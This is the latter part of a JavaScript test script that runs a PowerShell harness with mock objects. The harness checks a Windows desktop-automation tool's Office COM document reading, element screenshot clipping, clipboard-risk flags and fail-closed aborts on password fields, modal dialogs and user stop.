  ActivePresentation = [pscustomobject]@{ _tag = 'kwpp_pres'; Name = 'Deck.dps'; Slides = $mockSlidesCol }
  ActiveWindow = [pscustomobject]@{ _tag = 'kwpp_win'; View = [pscustomobject]@{ _tag = 'kwpp_view'; Slide = [pscustomobject]@{ _tag = 'kwpp_cur'; SlideIndex = 1; Shapes = [pscustomobject]@{ _tag = 'cur_shs'; Count = 0 } } } }
}
$kwppEx = Get-OfficeComStructuredExcerpt -TargetHwnd 7003 -WindowClass 'WPPMainFrame' -ComResolver { param($p) $script:seenProgId = $p; return $mockKwppApp }
Assert-Eq $script:seenProgId 'KWPP.Application' 'WPS Presentation resolves KWPP.Application'
Assert-Eq $kwppEx.slideTitles.Count 40 'PPT/WPS slideTitles capped at top-40'
Assert-Eq $kwppEx.slideTitles[0] 'Slide Title 1' 'Slide 1 title exact'
Assert-Eq $kwppEx.slideTitles[39] 'Slide Title 40' 'Slide 40 title exact'

# WPS RPC_E_CALL_REJECTED -> office_busy_editing
$kwppBusy = Get-OfficeComStructuredExcerpt -TargetHwnd 7003 -WindowClass 'WPPMainFrame' -ComResolver {
  param($p); throw (New-Object System.Runtime.InteropServices.COMException ('RPC_E_CALL_REJECTED', -2147418111))
}
Assert-Eq $kwppBusy.excerptSkipped 'office_busy_editing' 'WPS RPC_E_CALL_REJECTED maps to office_busy_editing'

# Audit-B P1-1 + Codex ReferenceEquals 3/3: $trackCom & $readComProp NEVER unroll IEnumerable (0/1/2-element ArrayList, COM collections) or flatten 2D Object[,], and $readRange.Value2 surfaces RPC_E_CALL_REJECTED
Add-Type -TypeDefinition @'
using System;
using System.Collections;
using System.Runtime.InteropServices;

public sealed class I6ComArrayListHost {
  public ArrayList Al0 = new ArrayList();
  public ArrayList Al1 = new ArrayList { "elem1" };
  public ArrayList Al2 = new ArrayList { "elem1", "elem2" };
  public object[,] Grid2D;
  public I6ComArrayListHost() {
    Grid2D = (object[,])Array.CreateInstance(typeof(object), new int[] { 2, 2 }, new int[] { 1, 1 });
    Grid2D.SetValue("H1", 1, 1); Grid2D.SetValue("H2", 1, 2);
    Grid2D.SetValue("V1", 2, 1); Grid2D.SetValue("V2", 2, 2);
  }
  public ArrayList Prop0 { get { return Al0; } }
  public ArrayList Prop1 { get { return Al1; } }
  public ArrayList Prop2 { get { return Al2; } }
  public object[,] Value2 { get { return Grid2D; } }
}

public sealed class I6ComSheet {
  public string Name { get; set; }
  public I6ComRange UsedRange { get; set; }
}

public sealed class I6ComCollection : IEnumerable {
  private readonly ArrayList _items = new ArrayList();
  public void Add(object item) { _items.Add(item); }
  public int Count { get { return _items.Count; } }
  public object Item(int index1Based) { return _items[index1Based - 1]; }
  public IEnumerator GetEnumerator() { return _items.GetEnumerator(); }
}

public sealed class I6ComRange : IEnumerable {
  private readonly ArrayList _cells = new ArrayList { "c1", "c2" };
  public I6ComCollection Rows { get; set; }
  public I6ComCollection Columns { get; set; }
  public object GridValue2;
  public bool ThrowBusyOnValue2;
  public string Address(bool rowAbs, bool colAbs) { return "A1:B2"; }
  public I6ComRange Resize(int r, int c) { return this; }
  public object Value2 {
    get {
      if (ThrowBusyOnValue2) throw new COMException("Call was rejected by callee (RPC_E_CALL_REJECTED)", unchecked((int)0x80010001));
      return GridValue2;
    }
  }
  public IEnumerator GetEnumerator() { return _cells.GetEnumerator(); }
}

public sealed class I6ComWorkbook {
  public string Name { get; set; }
  public I6ComCollection Worksheets { get; set; }
}

public sealed class I6ComExcelApp {
  public long Hwnd { get; set; }
  public I6ComWorkbook ActiveWorkbook { get; set; }
  public I6ComSheet ActiveSheet { get; set; }
  public object Selection { get { return null; } }
  public object ActiveCell { get { return null; } }
}
'@

# 1) Direct AST-extracted $trackCom & $readComProp: Codex ArrayList 0/1/2-element [object]::ReferenceEquals (3/3) + 2D Object[,]
$officeFnAst = $ast.Find({ param($n) $n -is [Management.Automation.Language.FunctionDefinitionAst] -and $n.Name -eq 'Get-OfficeComStructuredExcerpt' }, $true)
$trackAssignAst = $officeFnAst.Find({ param($n) $n -is [Management.Automation.Language.AssignmentStatementAst] -and $n.Left.VariablePath.UserPath -eq 'trackCom' }, $true)
$readAssignAst = $officeFnAst.Find({ param($n) $n -is [Management.Automation.Language.AssignmentStatementAst] -and $n.Left.VariablePath.UserPath -eq 'readComProp' }, $true)
Assert-True ($null -ne $trackAssignAst -and $null -ne $readAssignAst) 'Located real $trackCom and $readComProp inside Get-OfficeComStructuredExcerpt AST'

$comObjects = New-Object System.Collections.Generic.List[object]
$realTrackCom = Invoke-Expression $trackAssignAst.Right.Extent.Text
$realReadComProp = Invoke-Expression $readAssignAst.Right.Extent.Text

$alHost = New-Object I6ComArrayListHost
$alExpected = @(
  @{ prop = 'Prop0'; ref = $alHost.Al0; label = '0-element ArrayList' },
  @{ prop = 'Prop1'; ref = $alHost.Al1; label = '1-element ArrayList' },
  @{ prop = 'Prop2'; ref = $alHost.Al2; label = '2-element ArrayList' }
)
$psoNote = [pscustomobject]@{ Prop0 = $alHost.Al0; Prop1 = $alHost.Al1; Prop2 = $alHost.Al2; Value2 = $alHost.Grid2D }
$psoScript = [pscustomobject]@{}
$psoScript | Add-Member ScriptProperty Prop0 { return ,$alHost.Al0 }
$psoScript | Add-Member ScriptProperty Prop1 { return ,$alHost.Al1 }
$psoScript | Add-Member ScriptProperty Prop2 { return ,$alHost.Al2 }
$psoScript | Add-Member ScriptProperty Value2 { return ,$alHost.Grid2D }

$refEqPassedClr = 0
$refEqPassedNote = 0
$refEqPassedScript = 0
foreach ($case in $alExpected) {
  $origRef = $case.ref
  # CLR InvokeMember(GetProperty) path + nested & $trackCom (& $readComProp ...) + try expression
  $rClrDirect = & $realReadComProp $alHost $case.prop
  $rClrTracked = try { & $realTrackCom (& $realReadComProp $alHost $case.prop) } catch { $null }
  $trackedLast = $comObjects[$comObjects.Count - 1]
  Assert-True ([object]::ReferenceEquals($origRef, $rClrDirect)) "CLR readComProp preserves exact reference for $($case.label)"
  Assert-True ([object]::ReferenceEquals($origRef, $rClrTracked)) "CLR trackCom(readComProp) preserves exact reference for $($case.label)"
  Assert-True ([object]::ReferenceEquals($origRef, $trackedLast)) "comObjects list records exact reference for $($case.label)"
  $refEqPassedClr++

  # PSCustomObject NoteProperty path
  $rNoteTracked = try { & $realTrackCom (& $realReadComProp $psoNote $case.prop) } catch { $null }
  Assert-True ([object]::ReferenceEquals($origRef, $rNoteTracked)) "NoteProperty trackCom(readComProp) preserves exact reference for $($case.label)"
  $refEqPassedNote++

  # PSCustomObject ScriptProperty path
  $rScriptTracked = try { & $realTrackCom (& $realReadComProp $psoScript $case.prop) } catch { $null }
  Assert-True ([object]::ReferenceEquals($origRef, $rScriptTracked)) "ScriptProperty trackCom(readComProp) preserves exact reference for $($case.label)"
  $refEqPassedScript++
}
Assert-Eq $refEqPassedClr 3 'Codex ArrayList 0/1/2-element ReferenceEquals 3/3 PASS (CLR InvokeMember)'
Assert-Eq $refEqPassedNote 3 'Codex ArrayList 0/1/2-element ReferenceEquals 3/3 PASS (PSCustomObject NoteProperty)'
Assert-Eq $refEqPassedScript 3 'Codex ArrayList 0/1/2-element ReferenceEquals 3/3 PASS (PSScriptProperty)'

# 2D Object[,] preserved with Rank == 2 across all 3 paths
foreach ($srcObj in @($alHost, $psoNote, $psoScript)) {
  $gOut = & $realReadComProp $srcObj 'Value2'
  Assert-True ([object]::ReferenceEquals($alHost.Grid2D, $gOut)) 'readComProp preserves exact 2D Object[,] reference'
  Assert-True ($gOut -is [Array] -and $gOut.Rank -eq 2) 'readComProp preserves 2D Object[,] Rank==2'
}

# 2) End-to-end Get-OfficeComStructuredExcerpt with real IEnumerable CLR collections (0/1/2 sheets + IEnumerable UsedRange + 2D Value2 + Value2 RPC_E_CALL_REJECTED)
$e2eCollectionRefMatches = 0
foreach ($sheetCount in @(0, 1, 2)) {
  $wsCol = New-Object I6ComCollection
  for ($si = 1; $si -le $sheetCount; $si++) {
    $sh = New-Object I6ComSheet
    $sh.Name = "Tab_$si"
    $wsCol.Add($sh)
  }
  $rowsCol = New-Object I6ComCollection; $rowsCol.Add('r1'); $rowsCol.Add('r2')
  $colsCol = New-Object I6ComCollection; $colsCol.Add('c1'); $colsCol.Add('c2')
  $rng = New-Object I6ComRange
  $rng.Rows = $rowsCol
  $rng.Columns = $colsCol
  $rng.GridValue2 = $alHost.Grid2D
  $actSheet = New-Object I6ComSheet; $actSheet.Name = 'ActiveTab'; $actSheet.UsedRange = $rng
  $wb = New-Object I6ComWorkbook; $wb.Name = 'EnumBook.xlsx'; $wb.Worksheets = $wsCol
  $xlClrApp = New-Object I6ComExcelApp; $xlClrApp.Hwnd = [int64]7001; $xlClrApp.ActiveWorkbook = $wb; $xlClrApp.ActiveSheet = $actSheet

  $releasedRefs = New-Object System.Collections.Generic.List[object]
  $exClr = Get-OfficeComStructuredExcerpt -TargetHwnd 7001 -WindowClass 'XLMAIN' -ComResolver { param($p) return $xlClrApp } -ComReleaser { param($o) $releasedRefs.Add($o) }
  Assert-True ($null -ne $exClr -and $exClr.kind -eq 'excel') "IEnumerable Excel excerpt succeeds for $sheetCount sheets"
  Assert-Eq $exClr.rows.Count 2 "2D Value2 preserved 2 rows for $sheetCount sheets"
  Assert-Eq $exClr.rows[0].Count 2 "2D Value2 preserved 2 cols for $sheetCount sheets"
  Assert-Eq $exClr.rows[0][0] 'H1' "2D Value2 cell (1,1) exact for $sheetCount sheets"
  Assert-Eq $exClr.rows[1][1] 'V2' "2D Value2 cell (2,2) exact for $sheetCount sheets"
  if ($sheetCount -eq 0) {
    Assert-Eq $exClr.sheetNames.Count 1 '0-sheet collection falls back cleanly to activeSheet name'
    Assert-Eq $exClr.sheetNames[0] 'ActiveTab' 'Fallback sheet name is ActiveTab'
  } else {
    Assert-Eq $exClr.sheetNames.Count $sheetCount "Extracted all $sheetCount sheets from IEnumerable Worksheets without unrolling"
    Assert-Eq $exClr.sheetNames[0] 'Tab_1' "First sheet extracted from IEnumerable Worksheets ($sheetCount)"
  }
  $sawWsCol = $false; $sawRng = $false; $sawRows = $false; $sawCols = $false
  foreach ($rr in $releasedRefs) {
    if ([object]::ReferenceEquals($rr, $wsCol)) { $sawWsCol = $true }
    if ([object]::ReferenceEquals($rr, $rng)) { $sawRng = $true }
    if ([object]::ReferenceEquals($rr, $rowsCol)) { $sawRows = $true }
    if ([object]::ReferenceEquals($rr, $colsCol)) { $sawCols = $true }
  }
  Assert-True $sawWsCol "ComReleaser received exact IEnumerable Worksheets reference ($sheetCount sheets)"
  Assert-True $sawRng "ComReleaser received exact IEnumerable UsedRange reference ($sheetCount sheets)"
  Assert-True $sawRows "ComReleaser received exact IEnumerable Rows reference ($sheetCount sheets)"
  Assert-True $sawCols "ComReleaser received exact IEnumerable Columns reference ($sheetCount sheets)"
  $e2eCollectionRefMatches++
}
Assert-Eq $e2eCollectionRefMatches 3 'End-to-end IEnumerable Worksheets/UsedRange ReferenceEquals 3/3 PASS'

# 3) $readRange.Value2 throwing RPC_E_CALL_REJECTED on CLR/COM object MUST NOT be swallowed (PS 5.1 dot-access would silently swallow!)
$busyRng = New-Object I6ComRange
$busyRows = New-Object I6ComCollection; $busyRows.Add('r1'); $busyRows.Add('r2')
$busyCols = New-Object I6ComCollection; $busyCols.Add('c1'); $busyCols.Add('c2')
$busyRng.Rows = $busyRows; $busyRng.Columns = $busyCols; $busyRng.ThrowBusyOnValue2 = $true
$busySheet = New-Object I6ComSheet; $busySheet.Name = 'EditCell'; $busySheet.UsedRange = $busyRng
$busyWb = New-Object I6ComWorkbook; $busyWb.Name = 'Busy.xlsx'; $busyWb.Worksheets = (New-Object I6ComCollection)
$busyXlApp = New-Object I6ComExcelApp; $busyXlApp.Hwnd = [int64]7001; $busyXlApp.ActiveWorkbook = $busyWb; $busyXlApp.ActiveSheet = $busySheet
$xlValBusy = Get-OfficeComStructuredExcerpt -TargetHwnd 7001 -WindowClass 'XLMAIN' -ComResolver { param($p) return $busyXlApp }
Assert-True ($null -ne $xlValBusy) 'readRange.Value2 RPC_E_CALL_REJECTED returns structured busy result (not null)'
Assert-Eq $xlValBusy.excerptSkipped 'office_busy_editing' 'readRange.Value2 RPC_E_CALL_REJECTED maps to office_busy_editing via $readComProp'

$res.comReferenceEquals3of3AndValue2Rpc = $true
$res.wpsAndOfficeComExpansion = $true

# ============================================================================
# Grounding: screenshot(elementId, padding, clamp), element_info(x,y) cursorKind + 3-level chain,
# M5 visualStateConflict, Notepad ContentDialog 400ms FindFirst, peek_clipboard_risk, desktop_micro_batch
# ============================================================================
# 1. Resolve-ElementScreenshotClip (default 16, clamp 0..80, clamp to container bounds) + Invoke-Action screenshot(elementId, zoom, padding) + HDR warning
$clipDef = Resolve-ElementScreenshotClip -ElementRect @{ x = 100; y = 100; width = 80; height = 30 } -ContainerBounds @{ x = 0; y = 0; width = 1000; height = 700 }
Assert-Eq $clipDef.x 84 'Default padding=16 shifts x by -16'
Assert-Eq $clipDef.width 112 'Default padding=16 expands width by +32'
$clipClamp = Resolve-ElementScreenshotClip -ElementRect @{ x = 5; y = 4; width = 60; height = 20 } -Padding 200 -ContainerBounds @{ x = 0; y = 0; width = 100; height = 80 }
Assert-Eq $clipClamp.padding 80 'Padding > 80 clamped to 80'
Assert-Eq $clipClamp.x 0 'Left edge clamped to container x=0'
Assert-Eq $clipClamp.y 0 'Top edge clamped to container y=0'
Assert-Eq $clipClamp.width 100 'Right edge clamped to container width=100'
Assert-Eq $clipClamp.height 80 'Bottom edge clamped to container height=80'

# Invoke-Action 'screenshot' with elementId + zoom + padding + HDR warning end-to-end
$script:CapturedShotClip = $null
$script:CapturedShotZoom = 0.0
$script:MockShotToneMapped = $false
function Capture-Screenshot {
  param($WindowElement, $MaxWidth, $WindowOnly, $Clip, $ClipSpace, $Zoom, $Monitor, $Annotate, $SomBoxes, $HistoryPoints, $Grid, $GridCell, $GridStep, $GridMajorStep, $GridLabels, $PasswordRects)
  $script:CapturedShotClip = $Clip
  $script:CapturedShotZoom = $Zoom
  $out = [ordered]@{ ok = $true; width = $Clip.width; height = $Clip.height; zoom = $Zoom; minimized = $false; hdrActive = ([WindowsComputerUseNative]::IsMonitorHdrActive()) }
  if ($script:MockShotToneMapped) { $out['hdrToneMapped'] = $true }
  return $out
}
function Get-ObservationWindow { param($In, $Scope) return [ordered]@{ nativeWindowHandle = [int64]8000; processId = 950; className = 'AppWin'; name = 'App' } }
function Update-WindowCache { param($w) }
function Update-WindowIdentity { param($i, $w) }
[WindowsComputerUseNative]::Reset()
$wShot = New-Object WindowsComputerUseNative+WinRec; $wShot.Hwnd = 8000; $wShot.Pid = 950; $wShot.ClassName = 'AppWin'
[WindowsComputerUseNative]::Wins[8000] = $wShot
[WindowsComputerUseNative]::HdrFlag = $true
$elShot = New-Object I6Fix.AutomationElement; $elShot.Current.BoundingRectangle = New-Object I6Fix.Rect 200, 150, 90, 32; $elShot.Current.NativeWindowHandle = 8000
$script:ElementRegistry['uia:rt:80-99'] = @{ element = $elShot; hwnd = [int64]8000; boundingBox = @{ x = 200; y = 150; width = 90; height = 32; centerX = 245; centerY = 166 } }
$shotActRes = Invoke-Action 'screenshot' ([pscustomobject]@{ nativeWindowHandle = 8000; elementId = 'uia:rt:80-99'; zoom = 2.0; padding = 20 })
Assert-True $shotActRes.ok 'screenshot(elementId, zoom, padding) ok'
Assert-Eq $script:CapturedShotClip.x 180 'Clip x padded by 20'
Assert-Eq $script:CapturedShotClip.y 130 'Clip y padded by 20'
Assert-Eq $script:CapturedShotClip.width 130 'Clip width padded by 40'
Assert-Eq $script:CapturedShotClip.height 72 'Clip height padded by 40'
Assert-Eq $script:CapturedShotZoom 2.0 'Zoom passed through to Capture-Screenshot'
Assert-True $shotActRes.hdrActive 'HDR active surfaced on screenshot result'
Assert-True ($shotActRes.warning -match 'HDR') "HDR warning emitted (got '$($shotActRes.warning)')"
# When HDR->SDR tone mapping succeeded, hdrToneMapped=true is surfaced and washed-out warning is suppressed
$script:MockShotToneMapped = $true
$shotToneRes = Invoke-Action 'screenshot' ([pscustomobject]@{ nativeWindowHandle = 8000; elementId = 'uia:rt:80-99'; zoom = 2.0; padding = 20 })
Assert-True $shotToneRes.ok 'tone-mapped screenshot ok'
Assert-True $shotToneRes.hdrActive 'tone-mapped screenshot keeps hdrActive=true'
Assert-True $shotToneRes.hdrToneMapped 'tone-mapped screenshot surfaces hdrToneMapped=true'
Assert-True (-not $shotToneRes.Contains('warning')) "tone-mapped screenshot suppresses washed-out HDR warning (got '$($shotToneRes['warning'])')"
$script:MockShotToneMapped = $false
[WindowsComputerUseNative]::HdrFlag = $false

# 2. element_info(x, y): cursorKind + 3-level containmentChain
[WindowsComputerUseNative]::Reset()
$wUi = New-Object WindowsComputerUseNative+WinRec; $wUi.Hwnd = 8000; $wUi.Pid = 950; $wUi.Title = 'App'; $wUi.ClassName = 'AppWin'
[WindowsComputerUseNative]::Wins[8000] = $wUi; [WindowsComputerUseNative]::Front = 8000
[WindowsComputerUseNative]::MockCursorKind = 'hand'
$p4 = New-Object I6Fix.AutomationElement; $p4.Current.Name = 'Level4'; $p4.RuntimeId = [int[]]@(80,4); $p4.Parent = [I6Fix.AutomationElement]::RootElement
$p3 = New-Object I6Fix.AutomationElement; $p3.Current.Name = 'MainWindow'; $p3.Current.ControlType = [I6Fix.ControlType]::Window; $p3.RuntimeId = [int[]]@(80,3); $p4.AddChild($p3)
$p2 = New-Object I6Fix.AutomationElement; $p2.Current.Name = 'ToolbarGroup'; $p2.Current.ControlType = [I6Fix.ControlType]::Group; $p2.RuntimeId = [int[]]@(80,2); $p3.AddChild($p2)
$p1 = New-Object I6Fix.AutomationElement; $p1.Current.Name = 'ActionPanel'; $p1.Current.ControlType = [I6Fix.ControlType]::Pane; $p1.RuntimeId = [int[]]@(80,1); $p2.AddChild($p1)
$leaf = New-Object I6Fix.AutomationElement; $leaf.Current.Name = 'Submit'; $leaf.Current.ControlType = [I6Fix.ControlType]::Button; $leaf.RuntimeId = [int[]]@(80,0); $p1.AddChild($leaf)
[I6Fix.AutomationElement]::FocusedElement = $leaf
$eiRes = Invoke-Action 'element_info' ([pscustomobject]@{ x = 150; y = 120 })
Assert-Eq $eiRes.cursorKind 'hand' 'element_info(x,y) returns cursorKind'
Assert-Eq $eiRes.containmentChain.Count 3 'containmentChain capped at 3 parent levels'
Assert-Eq $eiRes.containmentChain[0].name 'ActionPanel' 'Level 1 parent exact'
Assert-Eq $eiRes.containmentChain[1].name 'ToolbarGroup' 'Level 2 parent exact'
Assert-Eq $eiRes.containmentChain[2].name 'MainWindow' 'Level 3 parent exact'

# 3. M5 BGRA visualStateConflict via Test-ElementVisualDisabledConflict
$grey2 = New-Object byte[] (16 * 8 * 4)
for ($i = 0; $i -lt (16 * 8); $i++) { $grey2[$i*4]=190; $grey2[$i*4+1]=190; $grey2[$i*4+2]=190; $grey2[$i*4+3]=255 }
$m5Hit = Test-ElementVisualDisabledConflict -Element $leaf -TestBgraBytes $grey2 -TestWidth 16 -TestHeight 8
Assert-Eq $m5Hit 'likely_visually_disabled_or_stale_uia' 'Greyed-out enabled element returns visualStateConflict'
$leafDisabled = New-Object I6Fix.AutomationElement; $leafDisabled.Current.IsEnabled = $false
Assert-Eq (Test-ElementVisualDisabledConflict -Element $leafDisabled -TestBgraBytes $grey2 -TestWidth 16 -TestHeight 8) $null 'Already UIA-disabled element does not report conflict'

# 4. close_window Notepad multi-tab ContentDialog caught by 400ms bounded FindFirst BEFORE 120-node BFS
$npRoot = New-Object I6Fix.AutomationElement; $npRoot.Current.Name = '*Untitled - Notepad'; $npRoot.Current.ControlType = [I6Fix.ControlType]::Window
for ($ti = 0; $ti -lt 160; $ti++) {
  $tabDec = New-Object I6Fix.AutomationElement; $tabDec.Current.Name = "TabNode $ti"
  $npRoot.AddChild($tabDec)
}
$cdHost = New-Object I6Fix.AutomationElement; $cdHost.Current.ClassName = 'ContentDialog'; $cdHost.Current.Name = 'Notepad'; $cdHost.Current.ControlType = [I6Fix.ControlType]::Pane
$btnSave = New-Object I6Fix.AutomationElement; $btnSave.Current.AutomationId = 'PrimaryButton'; $btnSave.Current.Name = 'Save'; $btnSave.Current.ControlType = [I6Fix.ControlType]::Button
$btnDont = New-Object I6Fix.AutomationElement; $btnDont.Current.AutomationId = 'SecondaryButton'; $btnDont.Current.Name = "Don't save"; $btnDont.Current.ControlType = [I6Fix.ControlType]::Button
$cdHost.AddChild($btnSave); $cdHost.AddChild($btnDont)
$npRoot.AddChild($cdHost)
$caughtDlg = Find-InProcessCloseModalDialog -WindowRoot $npRoot -MainWinTitle '*Untitled - Notepad' -TimeoutMs 400
Assert-True ($null -ne $caughtDlg) '400ms FindFirst catches ContentDialog placed past 160 decoy nodes'
Assert-Eq $caughtDlg.Current.ClassName 'ContentDialog' 'Caught ContentDialog container'
Assert-Eq $npRoot.FindFirstCalls 1 'Used FindFirst directly'

# 5. peek_clipboard_risk backend action — ZERO plaintext
$clipAct = Invoke-Action 'peek_clipboard_risk' ([pscustomobject]@{})
Assert-True $clipAct.ok 'peek_clipboard_risk ok'
Assert-True ($clipAct.available -and $clipAct.hasMultiline -and $clipAct.hasShellPipe -and -not $clipAct.hasAnsiEscape) 'peek_clipboard_risk flags accurate'
Assert-Eq $clipAct.bytes 42 'peek_clipboard_risk bytes exact'
Assert-True $clipAct.risky 'peek_clipboard_risk sets risky=true'
Assert-True (-not $clipAct.Contains('text') -and -not $clipAct.Contains('content') -and -not $clipAct.Contains('plaintext')) 'ZERO plaintext keys in peek_clipboard_risk response'

# 6. desktop_micro_batch: happy path + validation + 4 fail-closed abort triggers
[WindowsComputerUseNative]::Reset()
$wBatch = New-Object WindowsComputerUseNative+WinRec; $wBatch.Hwnd = 9000; $wBatch.Pid = 960; $wBatch.Title = 'Editor'; $wBatch.ClassName = 'Notepad'
[WindowsComputerUseNative]::Wins[9000] = $wBatch; [WindowsComputerUseNative]::Front = 9000
[I6Fix.AutomationElement]::FocusedElement = $null

# 6a. Reject disallowed action & cross-HWND step up-front
Assert-Throws { Invoke-DesktopMicroBatch -InputObject ([pscustomobject]@{ nativeWindowHandle = 9000; steps = @(@{ action = 'close_window' }) }) } 'INVALID_ARGUMENTS' 'Rejects non-allowlisted action'
Assert-Throws { Invoke-DesktopMicroBatch -InputObject ([pscustomobject]@{ nativeWindowHandle = 9000; steps = @(@{ action = 'click'; nativeWindowHandle = 9999 }) }) } 'INVALID_ARGUMENTS' 'Rejects cross-HWND step'

# 6b. Happy 3-step contiguous single-HWND slice
$ranActions = New-Object System.Collections.Generic.List[string]
$mbOk = Invoke-DesktopMicroBatch -InputObject ([pscustomobject]@{
  nativeWindowHandle = 9000
  steps = @(
    @{ action = 'focus' },
    @{ action = 'type_text'; text = 'abc' },
    @{ action = 'keypress'; keys = @('enter') }
  )
}) -StepExecutor {
  param($act, $argsObj, $idx)
  $ranActions.Add(($act + ':' + $argsObj['_wcuBatchIntermediate']))
  return [ordered]@{ ok = $true; action = $act }
}
Assert-True ($mbOk.ok -and -not $mbOk.aborted) '3-step micro-batch succeeds'
Assert-Eq $mbOk.completedSteps 3 'All 3 steps completed'
Assert-Eq ($ranActions -join ',') 'focus:True,type_text:True,keypress:False' 'Intermediate batch flags set correctly'

# 6c. Fail-closed on modal #32770 opening after step 0
$mbModal = Invoke-DesktopMicroBatch -InputObject ([pscustomobject]@{
  nativeWindowHandle = 9000
  steps = @(@{ action = 'keypress'; keys = @('ctrl','s') }, @{ action = 'type_text'; text = 'SHOULD_NOT_RUN' })
}) -StepExecutor {
  param($act, $argsObj, $idx)
  if ($idx -eq 0) {
    $wM = New-Object WindowsComputerUseNative+WinRec; $wM.Hwnd = 9001; $wM.Pid = 960; $wM.ClassName = '#32770'; $wM.Owner = 9000; $wM.Title = 'Save As'
    [WindowsComputerUseNative]::Wins[9001] = $wM
    $wBatch.Enabled = $false
  }
  return [ordered]@{ ok = $true; action = $act }
}
Assert-True ($mbModal.aborted -and -not $mbModal.ok) 'Micro-batch aborts on #32770 modal'
Assert-Eq $mbModal.completedSteps 1 'Step 2 never executed after modal opened'
Assert-Eq $mbModal.stopReason 'modal_dialog_opened' 'stopReason == modal_dialog_opened'
[void][WindowsComputerUseNative]::Wins.Remove(9001); $wBatch.Enabled = $true

# 6d. Fail-closed on password focus after step 0
$mbPwd = Invoke-DesktopMicroBatch -InputObject ([pscustomobject]@{
  nativeWindowHandle = 9000
  steps = @(@{ action = 'click' }, @{ action = 'type_text'; text = 'secret' })
}) -StepExecutor {
  param($act, $argsObj, $idx)
  if ($idx -eq 0) {
    $pwdEl = New-Object I6Fix.AutomationElement; $pwdEl.Current.IsPassword = $true; $pwdEl.Current.ProcessId = 960
    [I6Fix.AutomationElement]::FocusedElement = $pwdEl
  }
  return [ordered]@{ ok = $true; action = $act }
}
Assert-True $mbPwd.aborted 'Micro-batch aborts on password focus'
Assert-Eq $mbPwd.completedSteps 1 'Step 2 blocked after password focus'
Assert-Eq $mbPwd.stopReason 'password_focus_blocked' 'stopReason == password_focus_blocked'
[I6Fix.AutomationElement]::FocusedElement = $null

# 6e. Fail-closed on PID change after step 0
$mbPid = Invoke-DesktopMicroBatch -InputObject ([pscustomobject]@{
  nativeWindowHandle = 9000
  steps = @(@{ action = 'click' }, @{ action = 'click' })
}) -StepExecutor {
  param($act, $argsObj, $idx)
  if ($idx -eq 0) { $wBatch.Pid = 9999 }
  return [ordered]@{ ok = $true; action = $act }
}
Assert-True $mbPid.aborted 'Micro-batch aborts on PID change'
Assert-Eq $mbPid.completedSteps 1 'Step 2 blocked after PID change'
Assert-Eq $mbPid.stopReason 'target_pid_changed' 'stopReason == target_pid_changed'
$wBatch.Pid = 960

# 6f. Fail-closed on userStopped
[WindowsComputerUseNative]::StopFlag = $true
$mbStop = Invoke-DesktopMicroBatch -InputObject ([pscustomobject]@{
  nativeWindowHandle = 9000
  steps = @(@{ action = 'click' })
}) -StepExecutor { param($a,$b,$c) throw 'MUST_NOT_RUN_WHEN_USER_STOPPED' }
Assert-True ($mbStop.aborted -and $mbStop.userStopped) 'Micro-batch aborts immediately on userStopped'
Assert-Eq $mbStop.completedSteps 0 '0 steps executed when userStopped'
Assert-Eq $mbStop.stopReason 'userStopped' 'stopReason == userStopped'
[WindowsComputerUseNative]::StopFlag = $false

# 7. $internalInputActions input-mutex guard parity (bridge_fill_and_confirm & desktop_micro_batch acquire Enter-DesktopInput without polluting public 14-tool guard)
$script:EnterDesktopInputCount = 0
function Enter-DesktopInput { param([switch]$Skip) $script:EnterDesktopInputCount++; return 'mock-lease' }
$script:ExitDesktopInputCount = 0
function Exit-DesktopInput { param($Lease) if ($null -ne $Lease) { $script:ExitDesktopInputCount++ } }

# Read-only internal action does NOT acquire input lease
$null = Invoke-Action 'peek_clipboard_risk' ([pscustomobject]@{})
Assert-Eq $script:EnterDesktopInputCount 0 'peek_clipboard_risk does NOT acquire Enter-DesktopInput'

# bridge_fill_and_confirm acquires and releases Enter-DesktopInput even when arguments reject downstream
try { $null = Invoke-Action 'bridge_fill_and_confirm' ([pscustomobject]@{ nativeWindowHandle = 4000 }) } catch {}
Assert-Eq $script:EnterDesktopInputCount 1 'bridge_fill_and_confirm acquires Enter-DesktopInput via $internalInputActions'
Assert-Eq $script:ExitDesktopInputCount 1 'bridge_fill_and_confirm releases Enter-DesktopInput in finally'

# desktop_micro_batch acquires and releases Enter-DesktopInput
try { $null = Invoke-Action 'desktop_micro_batch' ([pscustomobject]@{ nativeWindowHandle = 9000; steps = @() }) } catch {}
Assert-Eq $script:EnterDesktopInputCount 2 'desktop_micro_batch acquires Enter-DesktopInput via $internalInputActions'
Assert-Eq $script:ExitDesktopInputCount 2 'desktop_micro_batch releases Enter-DesktopInput in finally'
$res.internalInputActionsGuarded = $true

$res.groundingContentDialogPastejackMicroBatch = $true
$res | ConvertTo-Json -Compress
`;
  writeFileSync(behavPath, '\uFEFF' + psBehav, 'utf8');
  const behavRun = spawnSync(
    powershell,
    ['-NoProfile', '-ExecutionPolicy', 'Bypass', '-File', behavPath, '-UiaPath', uiaPath, '-ScratchDir', scratch],
    {
      encoding: 'utf8',
      timeout: 60000,
      env: {
        ...process.env,
        NODE_ENV: 'test',
        WCU_BROWSER_HEADLESS: '1',
        WCU_TEST_NO_TAKEOVER: '1',
        WCU_INDICATOR: '0',
        WCU_BIDI_OFFLINE: '1',
      },
    },
  );
  if (behavRun.status !== 0) {
    throw new Error(`I6-W04 Behavioral harness failed (exit ${behavRun.status}):\nSTDOUT:\n${behavRun.stdout}\nSTDERR:\n${behavRun.stderr}`);
  }
  const behavLines = behavRun.stdout.trim().split(/\r?\n/);
  summary.behavioral = JSON.parse(behavLines[behavLines.length - 1]);

  console.log(JSON.stringify({ ok: true, suite: 'v7-iter6-w04-desktop-ps1', summary }, null, 2));
} finally {
  rmSync(scratch, { recursive: true, force: true });
}
